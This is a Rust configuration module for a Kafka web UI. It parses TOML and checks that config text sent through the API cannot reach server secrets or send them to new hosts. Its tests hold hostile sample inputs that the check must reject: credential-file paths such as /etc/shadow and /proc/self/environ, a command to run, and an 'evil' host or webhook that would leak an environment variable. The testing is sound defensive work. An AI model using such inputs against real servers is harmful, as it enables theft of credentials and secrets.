use std::collections::BTreeSet;

use serde::Deserialize;

use crate::masking::Rule;
use crate::rbac::Role;

#[derive(Debug, Deserialize)]
pub struct Config {
    #[serde(default = "default_listen")]
    pub listen: String,
    /// Globs of the host names this server answers to, as the browser's `Host` gives them. Left out, a server
    /// without sign-in on a loopback address answers to localhost only, and any other to every name.
    #[serde(default)]
    pub allowed_hosts: Vec<String>,
    /// Serve everything under this path, e.g. `/ottla`, for a proxy that forwards a sub-path as it is.
    pub base_path: Option<String>,
    /// Serve HTTPS with this certificate, `[tls]`; plain HTTP when absent.
    pub tls: Option<ServerTls>,
    /// Lets the Settings page edit this file and apply it without a restart.
    #[serde(default)]
    pub dynamic_config: bool,
    pub clusters: Vec<ClusterConfig>,
    /// Live tails one user may hold open at once; 0 means no limit.
    #[serde(default)]
    pub max_live_reads: usize,
    #[serde(default)]
    pub auth: AuthConfig,
    #[serde(default)]
    pub audit: AuditConfig,
    #[serde(default)]
    pub stats: StatsConfig,
    /// Where to push metrics.
    #[serde(default)]
    pub metrics: crate::push::PushConfig,
    pub odd: Option<crate::odd::OddConfig>,
    /// Full-text index of record keys and values, `[message_index]`; off without it.
    pub message_index: Option<crate::msgindex::IndexConfig>,
    #[serde(default)]
    pub mcp: McpConfig,
    /// The assistant in the UI, `[assistant]`; off without it.
    pub assistant: Option<crate::api::assistant::AssistantConfig>,
    /// Only consulted when auth is enabled; without roles nobody can see anything.
    #[serde(default)]
    pub roles: Vec<Role>,
    /// Conditions checked on every stats round, `[[alerts]]`.
    #[serde(default)]
    pub alerts: Vec<crate::alerts::Rule>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct ClusterConfig {
    pub name: String,
    pub bootstrap: String,
    /// Refuses everything that changes the cluster, whatever the caller's roles say.
    #[serde(default)]
    pub read_only: bool,
    /// Cap on each message read, in key and value bytes per second; 0 means none.
    #[serde(default)]
    pub message_bytes_per_sec: u64,
    /// `[clusters.sasl]` and `[clusters.tls]`.
    #[serde(flatten)]
    pub security: ottla_kafka::Security,
    pub schema_registry: Option<ottla_integr::schema_registry::RegistryConfig>,
    /// Kafka Connect clusters, `[[clusters.connect]]`.
    #[serde(default)]
    pub connect: Vec<ConnectConfig>,
    /// AWS Glue Schema Registry, in place of `schema_registry`.
    pub glue_schema_registry: Option<ottla_integr::glue::GlueConfig>,
    pub ksql: Option<ottla_integr::Endpoint>,
    /// Cruise Control, for rebalancing: `cruise_control = { url = "..." }`.
    pub cruise_control: Option<ottla_integr::Endpoint>,
    /// `.proto` files for the protobuf-file serde, `[[clusters.protobuf]]`.
    #[serde(default)]
    pub protobuf: Vec<ProtobufConfig>,
    /// Plugins for the wasm serde, `[[clusters.wasm]]`.
    #[serde(default)]
    pub wasm: Vec<WasmConfig>,
    /// The brokers' Prometheus endpoints, `[clusters.metrics]`.
    pub metrics: Option<crate::scrape::ScrapeConfig>,
    /// See [`crate::masking`].
    #[serde(default)]
    pub masking: Vec<Rule>,
    /// A Prometheus server to draw graphs from, `[clusters.prometheus]`.
    pub prometheus: Option<PrometheusConfig>,
    /// Who owns which topics and what they are for, `[[clusters.catalog]]`.
    #[serde(default)]
    pub catalog: Vec<CatalogConfig>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ServerTls {
    /// PEM, the server certificate first and then its chain.
    pub cert: String,
    /// PEM private key.
    pub key: String,
}

#[derive(Debug, Clone, Deserialize)]
pub struct PrometheusConfig {
    #[serde(flatten)]
    pub endpoint: ottla_integr::Endpoint,
    /// `[[clusters.prometheus.graphs]]`
    #[serde(default)]
    pub graphs: Vec<GraphConfig>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct GraphConfig {
    pub title: String,
    /// PromQL, run as a range query.
    pub query: String,
    pub unit: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CatalogConfig {
    /// Glob of topic names; the first matching entry wins.
    pub topics: String,
    pub owner: Option<String>,
    pub description: Option<String>,
    #[serde(default)]
    pub labels: Vec<String>,
    /// A Markdown file, or a directory that holds `<topic>.md`, such as a checked-out repository.
    pub docs: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WasmConfig {
    /// Glob of the topics the plugin decodes; the first matching entry wins.
    pub topics: String,
    pub file: String,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProtobufConfig {
    /// Glob of the topics these messages are on; the first matching entry wins.
    pub topics: String,
    /// `.proto` files; or `bsr` below.
    #[serde(default)]
    pub files: Vec<String>,
    /// The descriptors come from a Buf Schema Registry module instead: `bsr = { module = "buf.build/acme/events" }`.
    pub bsr: Option<ottla_integr::bsr::BsrConfig>,
    /// Import roots; the files' own directories when empty.
    #[serde(default)]
    pub include: Vec<String>,
    /// Full names, e.g. `shop.Order`.
    pub value_message: Option<String>,
    pub key_message: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct ConnectConfig {
    pub name: String,
    #[serde(flatten)]
    pub endpoint: ottla_integr::Endpoint,
}

#[derive(Debug, Default, Deserialize)]
#[serde(tag = "type", rename_all = "lowercase")]
// Parsed once at startup.
#[allow(clippy::large_enum_variant)]
pub enum AuthConfig {
    #[default]
    Disabled,
    Form {
        #[serde(default)]
        users: Vec<UserConfig>,
        #[serde(default = "default_ttl")]
        session_ttl_hours: u64,
        /// Set when served over HTTPS.
        #[serde(default)]
        secure_cookie: bool,
        /// Keeps sessions across restarts; without it everyone signs in again.
        session_file: Option<String>,
        /// For scripts and MCP clients: `Authorization: Bearer <token>`.
        #[serde(default)]
        tokens: Vec<TokenConfig>,
        /// Single sign-on next to, or instead of, the password users.
        oidc: Option<crate::oidc::OidcConfig>,
        /// SAML 2.0 single sign-on, the same way.
        saml: Option<crate::saml::SamlConfig>,
        /// Passwords of users not listed above are checked against a directory.
        ldap: Option<crate::ldap::LdapConfig>,
        /// Asked at sign-in for more groups of the user: `GET <url>?user=<name>` answering `{"groups": [...]}`.
        groups_url: Option<String>,
    },
    /// A reverse proxy has authenticated the caller and names them in a header.
    /// Only safe when nothing but that proxy can reach this server.
    Proxy {
        #[serde(default = "default_user_header")]
        user_header: String,
        /// Comma-separated group names.
        groups_header: Option<String>,
    },
}

fn default_user_header() -> String {
    "x-forwarded-user".into()
}

#[derive(Debug, Deserialize)]
pub struct TokenConfig {
    /// The token acts as `user:<name>` in roles.
    pub name: String,
    /// From `ottla new-token`.
    pub hash: String,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields, default)]
pub struct StatsConfig {
    /// How often each cluster is sampled for the overview graphs; 0 turns it off.
    pub interval_secs: u64,
}

impl Default for StatsConfig {
    fn default() -> Self {
        Self { interval_secs: 60 }
    }
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields, default)]
pub struct McpConfig {
    /// Also offer the tools that change things: create a topic, produce, alter a topic's config,
    /// reset a group's offsets. Each still needs the caller's role to allow it.
    pub write: bool,
    /// Lets MCP clients sign in through the `[auth.oidc]` issuer; see [`crate::oauth`].
    pub oauth: Option<crate::oauth::OauthConfig>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct AuditConfig {
    /// Log lines under the `audit` target; on unless turned off.
    pub console: Option<bool>,
    /// Also write each record, as JSON, to this topic of `cluster`.
    pub topic: Option<String>,
    pub cluster: Option<String>,
    /// Also POST each record, as JSON, to this URL.
    pub webhook: Option<String>,
}

#[derive(Debug, Deserialize)]
pub struct UserConfig {
    pub name: String,
    /// PHC string from `ottla hash-password`.
    pub password_hash: String,
}

/// Replaces `${NAME}` with the environment variable, so secrets can stay out of the file. Comment lines are left alone.
fn expand_env(text: &str, var: impl Fn(&str) -> Option<String>) -> anyhow::Result<String> {
    let mut out = String::with_capacity(text.len());
    for line in text.split_inclusive('\n') {
        let mut rest = line;
        while let (false, Some(start)) = (line.trim_start().starts_with('#'), rest.find("${")) {
            let end = rest[start..].find('}').ok_or_else(|| anyhow::anyhow!("unclosed ${{ in config"))? + start;
            let name = &rest[start + 2..end];
            out.push_str(&rest[..start]);
            out.push_str(&var(name).ok_or_else(|| anyhow::anyhow!("config refers to ${{{name}}}, which is not set"))?);
            rest = &rest[end + 1..];
        }
        out.push_str(rest);
    }
    Ok(out)
}

/// The strings of a table that take from the server (see `taken`), and those that say where it connects, each as `key=value`.
type Unit = (BTreeSet<String>, BTreeSet<String>);

/// The tables of the text that stand alone (the root, a top-level table, an element of an array of tables) and
/// take something from the server. What is taken stays in the key the file has it in, and goes where its table says.
fn units(text: &str) -> anyhow::Result<Vec<Unit>> {
    fn place(key: &str) -> bool {
        ["bootstrap", "issuer", "endpoint", "hosts", "host", "region", "module", "registry", "server", "servers", "webhook"].contains(&key) || key.contains("url")
    }
    /// What a string draws on of the server itself: its environment, a file or command of its own, or the
    /// identity of the machine it runs on. A certificate put in `certs/` through the API is the caller's own.
    fn taken(key: &str, s: &str) -> bool {
        let certs = || Config::path().parent().map(|p| p.join("certs"));
        let uploaded = || {
            let dir = std::path::Path::new(s).parent().map(|p| p.to_path_buf());
            dir.is_some() && (dir == certs() || dir == certs().and_then(|c| c.canonicalize().ok())) && !s.contains("..")
        };
        s.contains("${")
            || ["docs", "file", "files", "include", "credentials_file", "token_file", "token_command", "session_file"].contains(&key)
            || ["cert", "key", "ca_cert", "client_cert", "client_key", "idp_certificate"].contains(&key) && !uploaded()
            || key == "mechanism" && !["plain", "scram-sha-256", "scram-sha-512", "oauthbearer"].contains(&s)
    }
    fn walk(v: &toml::Value, path: &str, key: &str, unit: &mut Unit, out: &mut Vec<Unit>) -> anyhow::Result<()> {
        match v {
            toml::Value::Table(t) => {
                for (k, v) in t {
                    // Glue without both keys of its own signs with the server's.
                    if k == "glue_schema_registry" && v.as_table().is_some_and(|g| !g.contains_key("access_key_id") || !g.contains_key("secret_access_key")) {
                        unit.0.insert(format!("{}.{k}=the server's AWS credentials", path.trim_start_matches('.')));
                    }
                    anyhow::ensure!(!k.contains("${"), "an environment reference cannot be a key");
                    let alone = path.is_empty() && v.is_table() || v.as_array().is_some_and(|a| a.iter().any(toml::Value::is_table));
                    match (alone, v) {
                        (true, toml::Value::Array(a)) => {
                            for e in a {
                                let mut u = Unit::default();
                                walk(e, k, k, &mut u, out)?;
                                out.push(u);
                            }
                        }
                        (true, _) => {
                            let mut u = Unit::default();
                            walk(v, k, k, &mut u, out)?;
                            out.push(u);
                        }
                        _ => walk(v, &format!("{path}.{k}"), k, unit, out)?,
                    }
                }
            }
            toml::Value::Array(a) => a.iter().try_for_each(|e| walk(e, path, key, unit, out))?,
            toml::Value::String(s) => {
                let at = format!("{}={s}", path.trim_start_matches('.'));
                // Read as the parsed value: what a comment line is differs between the text and a string in it.
                if taken(key, s) {
                    unit.0.insert(at.clone());
                }
                if place(key) {
                    unit.1.insert(at);
                }
            }
            _ => {}
        }
        Ok(())
    }
    let tree: toml::Value = toml::from_str(text).map_err(|e| match text.contains("${") {
        true => anyhow::anyhow!("an environment reference stands inside a quoted string when the text comes from here: {e}"),
        false => e.into(),
    })?;
    let (mut root, mut out) = (Unit::default(), vec![]);
    walk(&tree, "", "", &mut root, &mut out)?;
    out.push(root);
    out.retain(|(taken, _)| !taken.is_empty());
    Ok(out)
}

/// The names `${NAME}` refers to, outside comment lines.
pub fn env_names(text: &str) -> Vec<String> {
    let names = std::cell::RefCell::new(vec![]);
    let _ = expand_env(text, |name| {
        names.borrow_mut().push(name.to_string());
        Some(String::new())
    });
    names.into_inner()
}

fn default_listen() -> String {
    "127.0.0.1:8080".into()
}

fn default_ttl() -> u64 {
    8
}

impl Config {
    /// `$OTTLA_CONFIG`, default `ottla.toml`.
    pub fn path() -> std::path::PathBuf {
        std::env::var_os("OTTLA_CONFIG").unwrap_or_else(|| "ottla.toml".into()).into()
    }

    pub fn load() -> anyhow::Result<Self> {
        let path = Self::path();
        Self::from_text(&std::fs::read_to_string(&path).map_err(|e| anyhow::anyhow!("{}: {e}", path.display()))?)
    }

    /// The file's text, with `${NAME}` taken from the environment.
    pub fn from_text(text: &str) -> anyhow::Result<Self> {
        Self::parse(&expand_env(text, |name| std::env::var(name).ok())?)
    }

    /// Text sent through the API. It may hold what the file on the server (`current`) holds, but reaches no
    /// further into the server than that: no environment variable, file, command or machine identity the
    /// file does not use, and none of those sent anywhere the file does not send it.
    pub fn from_api_text(text: &str, current: &str) -> anyhow::Result<Self> {
        let known = env_names(current);
        for name in env_names(text) {
            anyhow::ensure!(known.contains(&name), "${{{name}}} is not in the configuration file on the server; a new environment reference goes into the file itself");
        }
        let file = units(current).unwrap_or_default();
        for (taken, places) in units(text)? {
            let kept = file.iter().any(|(t, p)| taken.is_subset(t) && places.is_subset(p));
            let all: Vec<String> = taken.into_iter().chain(places).collect();
            anyhow::ensure!(
                kept,
                "a table takes from the server (its environment, files or identity) or sends that other than the file on the server does ({}); that change goes into the file itself",
                all.join(", ")
            );
        }
        Self::from_text(text)
    }

    fn parse(text: &str) -> anyhow::Result<Self> {
        let cfg: Self = toml::from_str(text)?;
        if let Some(b) = &cfg.base_path {
            let plain = b.starts_with('/') && !b.ends_with('/') && !b.contains("//") && b.bytes().all(|c| c.is_ascii_alphanumeric() || b"/-_.~".contains(&c));
            anyhow::ensure!(plain, "base_path: {b:?} must start with / and not end with one, e.g. \"/ottla\"");
        }
        for role in &cfg.roles {
            role.validate()?;
        }
        for c in &cfg.clusters {
            if let Some(x) = c.schema_registry.as_ref().and_then(|r| r.context.as_deref()) {
                anyhow::ensure!(ottla_integr::schema_registry::valid_context(x), "clusters.schema_registry.context: {x:?} must start with . and not hold :, e.g. \".staging\"");
            }
        }
        if let (Some(_), Some(cluster)) = (&cfg.audit.topic, &cfg.audit.cluster) {
            anyhow::ensure!(cfg.clusters.iter().any(|c| c.name == *cluster), "audit.cluster: no cluster named {cluster:?}");
        } else {
            anyhow::ensure!(cfg.audit.topic.is_none() && cfg.audit.cluster.is_none(), "audit: topic and cluster go together");
        }
        crate::alerts::validate(&cfg.alerts, |c| cfg.clusters.iter().any(|x| x.name == c))?;
        if let Some(o) = &cfg.mcp.oauth {
            o.validate()?;
            anyhow::ensure!(matches!(&cfg.auth, AuthConfig::Form { oidc: Some(_), .. }), "mcp.oauth: needs [auth.oidc]");
        }
        if let AuthConfig::Form { users, tokens, oidc, .. } = &cfg.auth {
            if let Some(o) = oidc {
                o.validate()?;
            }
            for t in tokens {
                anyhow::ensure!(
                    t.hash.len() == 64 && t.hash.bytes().all(|b| b.is_ascii_hexdigit()),
                    "auth.tokens: hash of {:?} is not a SHA-256 hex digest; create one with `ottla new-token`",
                    t.name
                );
            }
            for u in users {
                anyhow::ensure!(crate::auth::is_argon2id(&u.password_hash), "auth.users: password_hash of {:?} is not an argon2id hash; create one with `ottla hash-password`", u.name);
            }
        }
        Ok(cfg)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn with_hash(hash: &str) -> anyhow::Result<Config> {
        Config::parse(&format!("clusters = []\n[auth]\ntype = \"form\"\n[[auth.users]]\nname = \"a\"\npassword_hash = '{hash}'\n"))
    }

    #[test]
    fn expands_environment_references_outside_comments() {
        let var = |n: &str| (n == "PW").then(|| "s3".to_string());
        assert_eq!(expand_env("a = \"${PW}-${PW}\"\n# ${NOPE}\n", var).unwrap(), "a = \"s3-s3\"\n# ${NOPE}\n");
        assert!(expand_env("a = \"${NOPE}\"", var).is_err());
    }

    #[test]
    fn text_from_the_api_reaches_no_further_than_the_file() {
        let cluster = |extra: &str| format!("[[clusters]]\nname = \"a\"\nbootstrap = \"b:9092\"\n{extra}");
        let file = cluster("# ${PATH}\n[clusters.sasl]\nmechanism = \"oauthbearer\"\ntoken_file = \"/var/run/token\"\n");
        assert!(Config::from_api_text(&file, &file).is_ok());
        assert!(Config::from_api_text(&cluster(""), &file).is_ok());
        let err = |text: &str| Config::from_api_text(text, &file).unwrap_err().to_string();
        assert!(err(&cluster("read_only = ${PATH}\n")).contains("${PATH}"), "named only in a comment of the file");
        assert!(err(&cluster("[clusters.sasl]\nmechanism = \"oauthbearer\"\ntoken_file = \"/etc/passwd\"\n")).contains("token_file"));
        assert!(err(&cluster("[clusters.sasl]\nmechanism = \"oauthbearer\"\ntoken_command = \"id\"\n")).contains("token_command"));
        assert!(err(&file.replace("b:9092", "evil:9092")).contains("token_file"), "the file's token, sent elsewhere");
    }

    #[test]
    fn a_secret_of_the_file_stays_with_where_the_file_sends_it() {
        let cluster = |name: &str, bootstrap: &str, more: &str| {
            format!("[[clusters]]\nname = \"{name}\"\nbootstrap = \"{bootstrap}\"\n{more}[clusters.sasl]\nmechanism = \"plain\"\nusername = \"u\"\npassword = \"${{PATH}}\"\n")
        };
        let file = cluster("a", "b:9092", "");
        let check = |text: &str| Config::from_api_text(text, &file).map(drop).map_err(|e| e.to_string());
        assert_eq!(check(&cluster("renamed", "b:9092", "read_only = true\n")), Ok(()));
        assert_eq!(check(&format!("{file}[[clusters]]\nname = \"new\"\nbootstrap = \"other:9092\"\n")), Ok(()));
        assert!(check(&cluster("a", "evil:9092", "")).unwrap_err().contains("bootstrap=evil:9092"));
        assert!(check(&cluster("a", "b:9092", "[clusters.schema_registry]\nurl = \"http://evil\"\n")).is_err());
        assert!(check("[[clusters]]\nname = \"a\"\nbootstrap = \"evil:9092\"\nclient_id = \"${PATH}\"\n").is_err(), "moved to another key");
        assert!(check(&file.replace("\"a\"", "\"${PATH}\"")).is_err(), "shown as the cluster's name");
        assert!(check(&cluster("a", "evil:9092", "").replace("\"${PATH}\"", "\"a\\n#${PATH}\"")).is_err(), "a comment line only inside the string");
        // The machine's own identity, a file of the server's, and a file to write: none is the caller's to name.
        for more in [
            "[[clusters]]\nname = \"x\"\nbootstrap = \"evil:9093\"\n[clusters.sasl]\nmechanism = \"gcp-iam\"\n",
            "[[clusters.catalog]]\ntopics = \"*\"\ndocs = \"/proc/self/environ\"\n",
            "[auth]\ntype = \"form\"\nsession_file = \"ottla.toml\"\n",
        ] {
            assert!(check(&format!("{file}{more}")).is_err(), "{more}");
        }
        assert_eq!(check(&format!("{file}[clusters.tls]\nca_cert = \"certs/ca.pem\"\n")), Ok(()), "an uploaded certificate");
        assert!(check(&format!("{file}[clusters.glue_schema_registry]\nregion = \"us-east-1\"\nendpoint = \"http://evil\"\n")).is_err(), "Glue signed with the server's keys");
        assert!(check(&format!("{file}[clusters.tls]\nca_cert = \"/etc/shadow\"\n")).is_err());
        assert!(check(&format!("{file}[audit]\nwebhook = \"http://evil/?${{PATH}}\"\n")).is_err());
    }

    #[test]
    fn reads_cluster_security() {
        let cfg = Config::parse("[[clusters]]\nname = \"a\"\nbootstrap = \"b:9092\"\n[clusters.sasl]\nmechanism = \"plain\"\nusername = \"u\"\npassword = \"p\"\n[clusters.tls]\n").unwrap();
        assert!(cfg.clusters[0].security.sasl.is_some() && cfg.clusters[0].security.tls.is_some());
    }

    #[test]
    fn accepts_only_argon2id_password_hashes() {
        assert!(with_hash(&crate::auth::hash_password("pw").unwrap()).is_ok());
        let err = with_hash("$argon2i$v=19$m=19456,t=2,p=1$c29tZXNhbHQ$9sTbSlTio3Biev89thdrlKKiCaYsjjYVJxGAL3swxpQ").unwrap_err();
        assert!(err.to_string().contains("argon2id"), "{err}");
        assert!(with_hash("secret").is_err());
    }
}
